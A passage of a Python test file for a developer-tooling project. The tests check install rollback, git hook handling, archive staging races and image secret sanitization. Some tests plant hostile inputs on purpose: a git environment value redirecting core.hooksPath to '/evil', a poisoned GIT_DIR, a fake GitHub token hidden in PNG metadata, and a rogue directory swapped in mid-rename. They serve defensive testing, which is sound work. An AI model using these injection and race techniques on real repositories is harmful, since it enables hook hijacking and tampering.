 pend2=h2/'.cache/factorio-workbench/install-tx/pending.json';mg_gh2=h2/'.local/share/factorio-workbench/git-hooks';assert rc2!=0 and pend2.is_file()and _wbv42._is_active_managed_pre_push(mg_gh2/'pre-push');(h2/'.gitconfig.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],e2).returncode!=0;assert not pend2.exists()and _run_t([real_git,'config','--file',str(gcfg2),'--get','core.hooksPath'],e2).returncode!=0 and 'concurrent user comment' in gcfg2.read_text();h3=tp/'h3-42';e3=_ec(h3);sc3=tp/'sc3-42';sc3.mkdir();st3=tp/'st3-42';st3.mkdir();udir3=h3/'.config/systemd/user'
 _stub(sc3/'systemctl',f"#!/usr/bin/env python3\nimport pathlib,sys\nst=pathlib.Path({str(st3)!r});ud=pathlib.Path({str(udir3)!r})\nargs=[a for a in sys.argv[1:]if a not in('--user','--now')]\ncmd=args[0]if args else '';units=args[1:]\nif cmd in('enable','disable','start','stop'):\n for u in units:\n  if not(ud/u).is_file():sys.exit(1)\nif cmd in('is-enabled','is-active'):sys.exit(0 if(st/f'{{units[0]}}.{{cmd}}').exists()else 1)\nif cmd=='enable':\n for u in units:\n  (st/f'{{u}}.is-enabled').write_text('1')\n  if '--now' in sys.argv:(st/f'{{u}}.is-active').write_text('1')\nif cmd=='disable':\n for u in units:(st/f'{{u}}.is-enabled').unlink(missing_ok=True)\nif cmd=='start':\n for u in units:(st/f'{{u}}.is-active').write_text('1')\nif cmd=='stop':\n for u in units:(st/f'{{u}}.is-active').unlink(missing_ok=True)\nsys.exit(0)\n");e3s=dict(e3,PATH=f"{sc3}:{e3['PATH']}",WB_SIMULATE_CHECK_FAIL='1');assert _run_t([str(REPO/'install.sh'),'--systemd','--check-after'],e3s).returncode!=0;assert not(h3/'.cache/factorio-workbench/install-tx/pending.json').exists()and not list(st3.iterdir());h4=tp/'h4-42';e4=_ec(h4);_inst_ok(e4);ra4=h4/'code/ra4';rb4=h4/'code/rb4';ch4=tp/'ch4';ch4.mkdir()
 for rx in(ra4,rb4):_g(real_git,tp,e4,'init','-q','-b','main',str(rx));_g(real_git,rx,e4,'config','user.email','t@e.com');_g(real_git,rx,e4,'config','user.name','T')
 (ra4/'ok.txt').write_text('ok\n');(ra4/'SHA256SUMS').write_text(__import__('hashlib').sha256(b'ok\n').hexdigest()+'  ok.txt\n');_gac(ra4,e4,'a','.');(rb4/'SHA256SUMS').write_text(('f'*64)+'  missing.bin\n');_gac(rb4,e4,'b','.');_g(real_git,rb4,e4,'config','--local','core.hooksPath',str(ch4));e4_poison=dict(e4,GIT_DIR=str(rb4/'.git'),GIT_WORK_TREE=str(rb4),GIT_COMMON_DIR=str(rb4/'.git'));assert _rc0([_lbin(h4,'wb-verify'),'--repo',str(ra4)],e4_poison);_g(real_git,ra4,e4,'worktree','add','-q','-b','wt-a4',str(tp/'wta4'),'main');_g(real_git,rb4,e4,'checkout','-q','-b','precious-rb4');(rb4/'x').write_text('1');_gac(rb4,e4,'x','x');_g(real_git,rb4,e4,'checkout','-q','main');_g(real_git,rb4,e4,'checkout','-q','precious-rb4');assert _rc0([_lbin(h4,'wb-rm-worktree'),f"path:{tp/'wta4'}",'--delete-branch','--force'],e4_poison)
 assert _run_t([real_git,'-C',str(rb4),'rev-parse','--verify','precious-rb4'],e4).returncode==0;mixed_j='{"event":"selected_adapter","name":"NVIDIA RTX","device_type":"DiscreteGpu","backend":"Vulkan","selected_adapter":{"name":"llvmpipe","device_type":"Cpu","backend":"Vulkan"}}';assert wbrun_mod.verify_adapter_records('bevy-vulkan',wbrun_mod.extract_selected_adapter_records(mixed_j))[0]is False;h7=tp/'h7-42';(h7/'.cargo').mkdir(parents=True);ccfg7=h7/'.cargo/config.toml';ccfg7.write_text('[net]\nretry = 2\n');called_cb7=[];_wbc42.upsert_cargo_config(h7,dry=False,on_before_mutate=lambda d,t:called_cb7.append((d.read_text(),t.read_text())));assert len(called_cb7)==1 and '[profile.dev]' not in called_cb7[0][0]and '[profile.dev]' in called_cb7[0][1];fifo8=tp/'fifo42';os.mkfifo(fifo8);assert _run_t([_lbin(h4,'cross-review'),'--kind','doc','--goal','g','--file',str(fifo8),'--dry-run'],e4).returncode==2


def test_fast_r43_archive_exchange_both_sides(tmp_path):
 tp=tmp_path;arch_mod=_load_script('arch_r43',REPO/'bin'/'wb-archive-lab');v=tp/'vault';(v/'Plans').mkdir(parents=True);s=tp/'s43';s.mkdir();(s/'ok.txt').write_text('NEW\n');d=v/'Plans/d43';d.mkdir();(d/'old.txt').write_text('PRECIOUS_OLD\n');rogue=tp/'rogue43';rogue.mkdir();(rogue/'evil.txt').write_text('UNSCANNED\n');st_d=tp/'st43'
 def _swap_stage_at_exch():
  sr=st_d/'archive-stage';stgs=[p for p in sr.iterdir()if '.wb-stage-' in p.name];assert len(stgs)==1;os.rename(stgs[0],tp/'parked43');os.rename(rogue,stgs[0])
 old_e={k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE')};os.environ.update({'HOME':str(tp),'VAULT_DIR':str(v),'FACTORIO_WB_STATE':str(st_d)})
 try:rc=arch_mod.main([str(s),str(d),'--overwrite'],_before_exchange_hook=_swap_stage_at_exch)
 finally:
  for k,val in old_e.items():
   if val is None:os.environ.pop(k,None)
   else:os.environ[k]=val
 assert rc==2 and any((p.read_text()=='PRECIOUS_OLD\n' for p in tp.rglob('old.txt')))

def test_fast_r43_install_strict_snapshot_and_systemd_bus(tmp_path):
 import sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst;_a=False
 try:_inst._decode_snap_json({'kind':'corrupt_unknown_kind'})
 except ValueError:_a=True
 assert _a;_c=tmp_path/'keep_user_file.txt';_c.write_text('KEEP\n');_d={'managed':[(_c,{'kind':'bogus_kind'})],'absent_seed_files':[],'absent_dirs':[],'systemd_timers':{}};_b=False
 try:_inst.restore_managed_inventory(_d)
 except ValueError:_b=True
 assert _b and _c.read_text()=='KEEP\n';_e=tmp_path/'h-bus43';eb=_ec(_e);sc_b=tmp_path/'sc-bus43';sc_b.mkdir();_stub(sc_b/'systemctl','#!/bin/sh\necho "Failed to connect to bus: No medium found" >&2\nexit 1\n');assert _run_t([str(REPO/'install.sh'),'--systemd'],dict(eb,PATH=f"{sc_b}:{eb['PATH']}")).returncode!=0;assert not(_e/'.cache/factorio-workbench/install-tx/pending.json').exists()

def test_fast_r43_python_hook_main_module_pickling_and_wt_enum(tmp_path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;hd=tp/'hd43';hd.mkdir();_d=tp/'r43';_d.mkdir();_stub(hd/'pre-push.wb-chained','#!/usr/bin/env python3\nimport pickle, sys\ndef top_fn(x): return x + 1\nassert pickle.loads(pickle.dumps(top_fn))(41) == 42\nsys.exit(0)\n');assert _wbv._invoke_chained_hook_preserving_basename(hd/'pre-push.wb-chained',['origin','u'],b'',str(_d),dict(os.environ))==0;_a=REAL_GIT;e=_ec(tp);p1=tp/'p1-43';wt2=tp/'wt2-43';_g(_a,tp,e,'init','-q','-b','main',str(p1));_g(_a,p1,e,'config','user.email','t@e.com');_g(_a,p1,e,'config','user.name','T');(p1/'a').write_text('1');_gac(p1,e,'init','.');_g(_a,p1,e,'worktree','add','-q','-b','b2',str(wt2),'main');(wt2/'.githooks').mkdir();_stub(wt2/'.githooks/pre-push','#!/bin/sh\necho SIBLING_TRACKED\n');_g(_a,p1,e,'config','--local','core.hooksPath',str(wt2/'.githooks'));_c=_wbv._list_all_worktree_roots;_wbv._list_all_worktree_roots=lambda rp,ce,fallback_top='':([fallback_top]if fallback_top else[],False)
 try:
  _b=False
  try:_wbv.install_repo_pre_push_hook(p1,'/bin/true')
  except RuntimeError:_b=True
  assert _b and 'SIBLING_TRACKED' in(wt2/'.githooks/pre-push').read_text()
 finally:_wbv._list_all_worktree_roots=_c

def test_fast_r43_review_gate_relevant_remotes_deadline(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbconf as _wbc;_e=_load_script('rg_r43',REPO/'hooks'/'review-gate.py');_a=REAL_GIT;e=_ec(tp);_c=tp/'orig43.git';_init_bare(_c,e)
 _b=tp/'pr43';_g(_a,tp,e,'init','-q','-b','main',str(_b));_setup_repo_cfg(_b,_c,e);(_b/'a.rs').write_text('fn a(){}\n');_gac(_b,e,'c1','.');_g(_a,_b,e,'push','-q','-u','origin','main')
 _g(_a,_b,e,'checkout','-q','-b','feat43','main');(_b/'a.rs').write_text('fn a2(){}\n');_gac(_b,e,'c2','a.rs');_g(_a,_b,e,'push','-q','-u','origin','feat43')
 _g(_a,_b,e,'remote','add','offline-backup','/nonexistent/unreachable/backup43.git');_g(_a,_b,e,'config','remote.origin.gh-resolved','base')
 cd=_wbc.git_common_dir(str(_b));_f=_run_t([_a,'-C',str(_b),'rev-parse','main'],e).stdout.strip();_h=_run_t([_a,'-C',str(_b),'rev-parse','HEAD'],e).stdout.strip();_i=_run_t([_a,'-C',str(_b),'rev-parse','HEAD^{tree}'],e).stdout.strip()
 _d=os.environ.get('FACTORIO_WB_STATE');os.environ['FACTORIO_WB_STATE']=str(tp/'st-rg43')
 try:
  _wbc.write_code_review_marker(cd,_i,target_commit_oid=_h,base_oid=_f,kind='code',verdict='ok',authorizes_push=True,has_blockers=False,reviewer='codex',round_num=1)
  res=_e.handle({'tool':'shell','cwd':str(_b),'session_id':'s43','command':'gh pr create --title "ok" --body "ok"'})
  assert res is None
 finally:
  if _d is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=_d

def test_fast_r43_preserve_dist_bind_mount_and_inode_alias(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc;wt=tp/'wt43';(wt/'dist').mkdir(parents=True);(wt/'.git').write_text(f"gitdir: {tp/'fakegd'}\n")
 _b=b'ARTIFACT_43';(wt/'dist/app.bin').write_bytes(_b);sha=__import__('hashlib').sha256(_b).hexdigest()
 _a=tp/'alias-preserve43';(_a/'dist').mkdir(parents=True);os.link(wt/'dist/app.bin',_a/'dist/app.bin')
 _e={'ok':False,'unique':[{'rel_path':'dist/app.bin','src_path':str(wt/'dist/app.bin'),'sha256':sha,'is_exec':False,'bytes':len(_b),'reason':'missing-in-primary'}],'unsafe':[],'primary_repo':''}
 _f,_,_c=_wbc.preserve_dist_artifacts(wt,_e,_a)
 assert not _f and _c
 _g,_,_d=_wbc.preserve_dist_artifacts(wt,_e,tp/'mnt-preserve43',_mountinfo_text=f'99 1 259:2 /wt43/sub {tp/"mnt-preserve43"} rw - ext4 /dev/nvme0n1p2 rw\n88 1 259:2 / {tp} rw - ext4 /dev/nvme0n1p2 rw\n')
 assert not _g and _d

def test_fast_r43_wb_status_git_env_isolation(tmp_path):
 tp=tmp_path;_c=_load_script('wbs_r43',REPO/'bin'/'wb-status');_a=REAL_GIT;e=_ec(tp);ra=tp/'ra43';rb=tp/'rb43'
 for r in(ra,rb):_g(_a,tp,e,'init','-q','-b','main',str(r));_g(_a,r,e,'config','user.email','t@e.com');_g(_a,r,e,'config','user.name','T');(r/'f').write_text(r.name);_gac(r,e,'c','.')
 _d=_run_t([_a,'-C',str(ra),'rev-parse','HEAD'],e).stdout.strip();_b=os.environ.get('GIT_DIR');os.environ['GIT_DIR']=str(rb/'.git')
 try:rc,_e,_=_c._run_line_checked(['git','-C',str(ra),'rev-parse','HEAD'])
 finally:
  if _b is None:os.environ.pop('GIT_DIR',None)
  else:os.environ['GIT_DIR']=_b
 assert rc==0 and _e==_d


def test_fast_r44_archive_quarantine_unscanned_dest(tmp_path):
 tp=tmp_path;arch_mod=_load_script('arch_r44',REPO/'bin'/'wb-archive-lab')
 for hook_kw in('_before_exchange_hook','_at_exchange_syscall_hook'):
  sub=tp/hook_kw;v=sub/'vault';(v/'Plans').mkdir(parents=True);s=sub/'s';s.mkdir();(s/'ok.txt').write_text('NEW\n');d=v/'Plans/d';d.mkdir();(d/'old.txt').write_text('PRECIOUS_OLD\n');rogue=sub/'rogue';rogue.mkdir();(rogue/'evil.txt').write_text('UNSCANNED\n');st_d=sub/'st'
  def _swap(sr=st_d/'archive-stage',pk=sub/'parked',rg=rogue):
   stgs=[p for p in sr.iterdir()if '.wb-stage-' in p.name];assert len(stgs)==1;os.rename(stgs[0],pk);os.rename(rg,stgs[0])
  old_e={k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE')};os.environ.update({'HOME':str(sub),'VAULT_DIR':str(v),'FACTORIO_WB_STATE':str(st_d)})
  try:rc=arch_mod.main([str(s),str(d),'--overwrite'],**{hook_kw:_swap})
  finally:
   for k,val in old_e.items():
    if val is None:os.environ.pop(k,None)
    else:os.environ[k]=val
  assert rc==2 and(d/'old.txt').read_text()=='PRECIOUS_OLD\n' and(not(d/'evil.txt').exists())and(not list(v.rglob('evil.txt')))

def test_fast_r44_primary_dist_bind_mount_blocked(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc;prim=tp/'prim44';wt=tp/'wt44';(prim/'dist').mkdir(parents=True);(wt/'dist').mkdir(parents=True);(wt/'.git').write_text(f"gitdir: {tp/'gd44'}\n")
 (wt/'dist/app.bin').write_bytes(b'ONLY_COPY');os.link(wt/'dist/app.bin',prim/'dist/app.bin')
 _a=_wbc.inspect_unique_dist_artifacts(wt,primary_repo=prim)
 assert not _a['ok']and len(_a['unique'])==1
 (prim/'dist/app.bin').unlink();(prim/'dist/app.bin').write_bytes(b'ONLY_COPY')
 mi=f'99 1 259:2 /wt44/dist {prim/"dist"} rw - ext4 /dev/nvme0n1p2 rw\n88 1 259:2 / {tp} rw - ext4 /dev/nvme0n1p2 rw\n'
 _b=_wbc.inspect_unique_dist_artifacts(wt,primary_repo=prim,_mountinfo_text=mi)
 assert not _b['ok']and len(_b['unique'])==1

def test_fast_r44_python_hook_mp_spawn(tmp_path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;hd=tp/'hd44';hd.mkdir();_a=tp/'r44';_a.mkdir();_stub(hd/'pre-push','#!/bin/sh\n# factorio-workbench-managed-pre-push-v1\nexec /bin/true run --invoked-hook "$0" -- "$@"\n');_stub(hd/'pre-push.wb-chained','#!/usr/bin/env python3\nimport multiprocessing as mp, os, sys\ndef sq(v): return v * v\nif __name__ == "__main__":\n assert os.path.basename(sys.argv[0]) == "pre-push"\n ctx = mp.get_context("spawn")\n with ctx.Pool(1) as pool:\n  assert pool.apply(sq, (7,)) == 49\n sys.exit(0)\n');assert _wbv._invoke_chained_hook_preserving_basename(hd/'pre-push.wb-chained',['origin','u'],b'',str(_a),dict(os.environ))==0

def _fast_no_orca(h):
 (h/'.local/bin').mkdir(parents=True,exist_ok=True)
 for nm in('orca','orca-ide'):_stub(h/'.local/bin'/nm,'#!/bin/sh\nexit 0\n')

def test_fast_r44_systemd_activation_fail_and_cargo_conc(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst;h1=tp/'h1-44';_fast_no_orca(h1);e1=_ec(h1);sc=tp/'sc44';sc.mkdir()
 _stub(sc/'systemctl','#!/bin/sh\ncase "$*" in *enable*) exit 1;; *) exit 0;; esac\n')
 assert _run_t([str(REPO/'install.sh'),'--systemd'],dict(e1,PATH=f"{sc}:{e1['PATH']}")).returncode!=0
 assert not(h1/'.local/share/factorio-workbench/install-state.json').exists()
 h2=tp/'h2-44';_fast_no_orca(h2);e2=_ec(h2);(h2/'.cargo').mkdir(parents=True);ccfg=h2/'.cargo/config.toml';ccfg.write_text('[net]\nretry = 2\n')
 saved={k:os.environ.get(k)for k in('HOME','XDG_CONFIG_HOME','XDG_DATA_HOME','CODEX_HOME','GEMINI_CLI_HOME','FACTORIO_WB_STATE','PATH')}
 for k in('HOME','XDG_CONFIG_HOME','XDG_DATA_HOME','CODEX_HOME','GEMINI_CLI_HOME','PATH'):
  if k in e2:os.environ[k]=e2[k]
 os.environ['FACTORIO_WB_STATE']=str(h2/'.local/share/factorio-workbench/state')
 def _conc_cargo(p:Path):
  if p.name=='config.toml':p.write_text('[net]\nretry = 99\n# USER_CARGO_EDIT\n')
 try:import argparse as _ap;rc_c=_inst.run_install_with_rollback(_ap.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=_conc_cargo)
 finally:
  for k,v in saved.items():
   if v is None:os.environ.pop(k,None)
   else:os.environ[k]=v
 assert rc_c!=0 and 'USER_CARGO_EDIT' in ccfg.read_text()

def test_fast_r44_visual_png_validation_and_ztxt_secret(tmp_path):
 tp=tmp_path;import struct,zlib;_a=_load_script('cr_r44',REPO/'bin'/'cross-review')
 def _ch(t,d):
  return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&4294967295)
 _g=_ch(b'IHDR',struct.pack('>IIBBBBB',1,1,8,2,0,0,0));_h=_ch(b'IDAT',zlib.compress(b'\x00\x11"3'));_i=_ch(b'IEND',b'');_b=tp/'trunc.png';_b.write_bytes(b'\x89PNG\r\n\x1a\n'+_g[:14]);_e=False
 try:_a.prepare_visual_attachments([],[str(_b)])
 except ValueError:_e=True
 assert _e;tok='ghp_'+'Z'*34;_l=_ch(b'zTXt',b'Comment\x00\x00'+zlib.compress(f'leak={tok}'.encode('ascii')));_f=tp/'zsec.png';_f.write_bytes(b'\x89PNG\r\n\x1a\n'+_g+_l+_h+_i);_c=False
 try:_a.prepare_visual_attachments([],[str(_f)])
 except _a._SecretDetectedError:_c=True
 assert _c;_d=_ch(b'tEXt',b'Author\x00Alice');_j=tp/'ok.png';_j.write_bytes(b'\x89PNG\r\n\x1a\n'+_g+_d+_h+_i);_k,_=_a.prepare_visual_attachments([],[str(_j)]);assert len(_k)==1 and b'Alice' not in _k[0][1]

def test_fast_r44_review_gate_get_url_shared_deadline(tmp_path:Path):
 tp=tmp_path;import time as _tm;_b=_load_script('rg_r44',REPO/'hooks'/'review-gate.py');real_git=REAL_GIT;e=_ec(tp);b=tp/'b44.git';_init_bare(b,e)
 _a=tp/'pr44';_g(real_git,tp,e,'init','-q','-b','main',str(_a));_setup_repo_cfg(_a,b,e);(_a/'a').write_text('1');_gac(_a,e,'c1','.');_g(real_git,_a,e,'push','-q','-u','origin','main')
 _g(real_git,_a,e,'checkout','-q','-b','feat44','main');(_a/'a').write_text('2');_gac(_a,e,'c2','a');_g(real_git,_a,e,'push','-q','-u','origin','feat44')
 for i in range(4):_g(real_git,_a,e,'remote','add',f'f{i}',str(b));_g(real_git,_a,e,'config',f'remote.f{i}.gh-resolved',f'u/r{i}')
 _g(real_git,_a,e,'config','remote.origin.gh-resolved','base');_b._PR_GATE_BUDGET_S=0.25
 slow_git=tp/'sgit';slow_git.mkdir();_stub(slow_git/'git',f'#!/bin/sh\ncase "$*" in *"symbolic-ref"*|*"config"*|*"remote get-url"*) sleep 0.12;; esac\nexec {real_git!r} "$@"\n')
 old_p=os.environ.get('PATH');os.environ['PATH']=f"{slow_git}:{old_p}";t0=_tm.monotonic()
 try:res=_b.handle({'tool':'shell','cwd':str(_a),'session_id':'s44','command':'gh pr create --title "t" --body "b"'})
 finally:os.environ['PATH']=old_p or ''
 assert res is not None and res.get('decision')=='deny' and(_tm.monotonic()-t0)<0.85

def test_fast_r45_archive_exchange_all_three_cases(tmp_path:Path):
 tp=tmp_path;am=_load_script('arch_r45',REPO/'bin'/'wb-archive-lab')
 for mode in('both_mismatch','rev_fail','inplace_mut'):
  sub=tp/mode;v=sub/'vault';(v/'Plans').mkdir(parents=True);s=sub/'s';s.mkdir();(s/'ok.txt').write_text('NEW\n')
  d=v/'Plans/d';d.mkdir();(d/'old.txt').write_text('PRECIOUS_OLD\n');rg1=sub/'rg1';rg1.mkdir();(rg1/'evil.txt').write_text('EVIL1\n');rg2=sub/'rg2';rg2.mkdir();(rg2/'evil2.txt').write_text('EVIL2\n');st=sub/'st'
  orig_ex=am._linux_rename_exchange;calls=[0]
  def _ex_wrap(*a,_m=mode,_ox=orig_ex,_c=calls,**kw):
   _c[0]+=1
   if _m=='rev_fail' and _c[0]>=2:return(False,5)
   return _ox(*a,**kw)
  def _hook(_m=mode,sr=st/'archive-stage',dd=d,r1=rg1,r2=rg2,pk=sub/'pk',pk2=sub/'pk2'):
   stgs=[p for p in sr.iterdir()if '.wb-stage-' in p.name];assert len(stgs)==1
   if _m=='inplace_mut':(stgs[0]/'ok.txt').write_text('MUTATED_AT_SYSCALL\n');(stgs[0]/'sneak.txt').write_text('UNSCANNED\n')
   elif _m=='rev_fail':os.rename(stgs[0],pk);os.rename(r1,stgs[0])
   else:os.rename(stgs[0],pk);os.rename(r1,stgs[0]);os.rename(dd,pk2);os.rename(r2,dd)
  old_e={k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE')};os.environ.update({'HOME':str(sub),'VAULT_DIR':str(v),'FACTORIO_WB_STATE':str(st)});am._linux_rename_exchange=_ex_wrap
  try:rc=am.main([str(s),str(d),'--overwrite'],_at_exchange_syscall_hook=_hook)
  finally:
   am._linux_rename_exchange=orig_ex
   for k,val in old_e.items():
    if val is None:os.environ.pop(k,None)
    else:os.environ[k]=val
  assert rc==2 and not list(v.rglob('evil*.txt'))and not list(v.rglob('sneak.txt'))and any(p.read_text()=='PRECIOUS_OLD\n' for p in sub.rglob('old.txt'))

def test_fast_r45_install_unmanaged_dir_and_systemd_states(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst;h1=tp/'h1';_fast_no_orca(h1);e1=_ec(h1);skd=h1/'.agents/skills/cross-review';skd.mkdir(parents=True);(skd/'SKILL.md').write_text('# old\n');(skd/'custom_user.md').write_text('KEEP_ME\n')
 assert _run_t([str(REPO/'install.sh')],e1).returncode!=0
 assert(skd/'custom_user.md').read_text()=='KEEP_ME\n'
 h2=tp/'h2';e2=_ec(h2);_a=tp/'emptyb';_a.mkdir()
 for nm in('python3','git','sh'):
  _b=__import__('shutil').which(nm)
  if _b:(_a/nm).symlink_to(_b)
 assert _run_t([str(REPO/'install.sh'),'--systemd'],dict(e2,PATH=str(_a))).returncode!=0
 h3=tp/'h3';_fast_no_orca(h3);e3=_ec(h3);sc=tp/'sc';sc.mkdir();st=tp/'st';st.mkdir();(st/'vault-backup.timer.state').write_text('enabled-runtime')
 _stub(sc/'systemctl',f"#!/usr/bin/env python3\nimport pathlib,sys\nst=pathlib.Path({str(st)!r});a=[x for x in sys.argv[1:]if x!='--user'];cmd=a[0]if a else '';rt='--runtime' in a;us=[x for x in a[1:]if not x.startswith('-')]\nif cmd=='is-enabled':\n sf=st/f'{{us[0]}}.state'\n v=sf.read_text().strip()if sf.exists()else 'disabled'\n print(v);sys.exit(0 if v.startswith('enabled')else 1)\nif cmd=='is-active':sys.exit(0 if(st/f'{{us[0]}}.act').exists()else 1)\nif cmd=='enable':\n for u in us:(st/f'{{u}}.state').write_text('enabled-runtime' if rt else 'enabled');('--now' in a)and(st/f'{{u}}.act').write_text('1')\nif cmd=='disable':\n for u in us:(st/f'{{u}}.state').unlink(missing_ok=True)\nif cmd=='stop':\n for u in us:(st/f'{{u}}.act').unlink(missing_ok=True)\nsys.exit(0)\n")
 assert _run_t([str(REPO/'install.sh'),'--systemd','--check-after'],dict(e3,PATH=f"{sc}:{e3['PATH']}",WB_SIMULATE_CHECK_FAIL='1')).returncode!=0
 assert(st/'vault-backup.timer.state').read_text()=='enabled-runtime'

def test_fast_r45_visual_jpeg_gif_webp_sanitization(tmp_path:Path):
 tp=tmp_path;import struct,zlib;cr=_load_script('cr_r45',REPO/'bin'/'cross-review')
 base_jpg=(b'\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x02\x00\x00\x01\x00\x01\x00\x00\xff\xdb\x00C\x00\x08\x04\x04\x04\x04\x04\x05\x05\x05\x05\x05\x05\x06\x06\x06\x06\x06\x06\x06\x06\x06\x06\x06\x06\x06\x07\x07\x07\x08\x08\x08\x07\x07\x07\x06\x06\x07\x07\x08\x08\x08\x08\t\t\t\x08\x08\x08\x08\t\t\n\n\n\x0c\x0c\x0b\x0b\x0e\x0e\x0e\x11\x11\x14\xff\xc4\x00L\x00\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x06\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x06\x07\x10\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x11\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xc0\x00\x11\x08\x00\x02\x00\x02\x03\x01"\x00\x02\x11\x00\x03\x11\x00')
 sos_j=b'\xff\xda\x00\x0c\x03\x01\x00\x02\x11\x03\x11\x00?\x00\x8b\x00M\x7f\x7f';com=b'\xff\xfe\x00\x09SECRET1'
 jpg=tp/'p.jpg';jpg.write_bytes(base_jpg+sos_j+com+sos_j+b'\xff\xd9')
 _j,_=cr.prepare_visual_attachments([],[str(jpg)]);assert b'SECRET1' not in _j[0][1]
 _b=tp/'bad.gif';_b.write_bytes(b'GIF89a'+struct.pack('<HHBBB',1,1,0,0,0)+b'\x2c'+struct.pack('<HHHHB',0,0,2,2,0)+b'\x02\x02\x44\x01\x00\x3b')
 _e=False
 try:cr.prepare_visual_attachments([],[str(_b)])
 except ValueError:_e=True
 assert _e
 _c=tp/'ok.gif';_c.write_bytes(b'GIF89a'+struct.pack('<HHBBB',1,1,0,0,0)+b'\x21\xfe\x05STRIP\x00\x2c'+struct.pack('<HHHHB',0,0,1,1,0)+b'\x02\x02\x44\x01\x00\x3b')
 _k,_=cr.prepare_visual_attachments([],[str(_c)]);assert b'STRIP' not in _k[0][1]
 _a=b'VP8X'+struct.pack('<I',10)+b'\x0c\x00\x00\x00\x01\x00\x00\x01\x00\x00';_d=tp/'bad.webp';_d.write_bytes(b'RIFF'+struct.pack('<I',4+len(_a))+b'WEBP'+_a)
 _f=False
 try:cr.prepare_visual_attachments([],[str(_d)])
 except ValueError:_f=True
 assert _f
 vp8l_real=b'VP8L\x0f\x00\x00\x00/\x01@\x00\x00\x07\x10\xf5\x8f\xfe\x07"\xa2\xff\x01\x00';_m=b'EXIF'+struct.pack('<I',4)+b'META';_g=b'WEBP'+_a+vp8l_real+_m;_h=tp/'ok.webp';_h.write_bytes(b'RIFF'+struct.pack('<I',len(_g))+_g)
 _i,_=cr.prepare_visual_attachments([],[str(_h)]);assert b'META' not in _i[0][1]and(_i[0][1][20]&0x0c)==0
 def _pch(t,d):return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
 bad_png=tp/'bad_raster.png';bad_png.write_bytes(b'\x89PNG\r\n\x1a\n'+_pch(b'IHDR',struct.pack('>IIBBBBB',4,4,8,2,0,0,0))+_pch(b'IDAT',zlib.compress(b'\x00\x11\x22\x33'))+_pch(b'IEND',b''))
 p_err=False
 try:cr.prepare_visual_attachments([],[str(bad_png)])
 except ValueError:p_err=True
 assert p_err

def test_fast_r45_nested_and_bare_repo_hook_preservation(tmp_path):
 tp=tmp_path;h=tp/'h';_fast_no_orca(h);e=_ec(h);rg=REAL_GIT;_a=h/'projects/org/app';_b=h/'git/srv.git';_a.parent.mkdir(parents=True);_b.parent.mkdir(parents=True);_g(rg,tp,e,'init','-q','-b','main',str(_a));_stub(_a/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');_g(rg,tp,e,'init','-q','--bare','-b','main',str(_b));_stub(_b/'hooks/proc-receive','#!/bin/sh\nexit 0\n');_inst_ok(e);assert _run_t([rg,'-C',str(_a),'config','--local','--get','core.hooksPath'],e).stdout.strip()==str((_a/'.git/hooks').resolve());assert _run_t([rg,'--git-dir',str(_b),'config','--local','--get','core.hooksPath'],e).stdout.strip()==str((_b/'hooks').resolve())

def test_fast_r45_mountinfo_fail_closed_and_git_config_scrub(tmp_path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc,wbconf as _wbcf;orig_open=open
 def _deny_mi(f,*a,**kw):
  if str(f)=='/proc/self/mountinfo':raise PermissionError('blocked')
  return orig_open(f,*a,**kw)
 import builtins as _bi;_bi.open=_deny_mi
 try:err_m=_wbc._check_bind_mount_alias(str(tp),[str(tp/'wt')])
 finally:_bi.open=orig_open
 assert err_m is not None;scrubbed=_wbcf.scrub_git_context_env({'PATH':'/bin','GIT_DIR':'/x','GIT_NAMESPACE':'ns','GIT_CONFIG_PARAMETERS':"'core.hooksPath=/evil'",'GIT_CONFIG_COUNT':'1','GIT_CONFIG_KEY_0':'core.hooksPath','GIT_CONFIG_VALUE_0':'/evil'});assert 'GIT_NAMESPACE' not in scrubbed and 'GIT_CONFIG_PARAMETERS' not in scrubbed and('GIT_CONFIG_COUNT' not in scrubbed)and('GIT_CONFIG_KEY_0' not in scrubbed)and(scrubbed['PATH']=='/bin')

def test_fast_r46_uninstall_skill_symlink_and_missing_repo_skill(tmp_path):
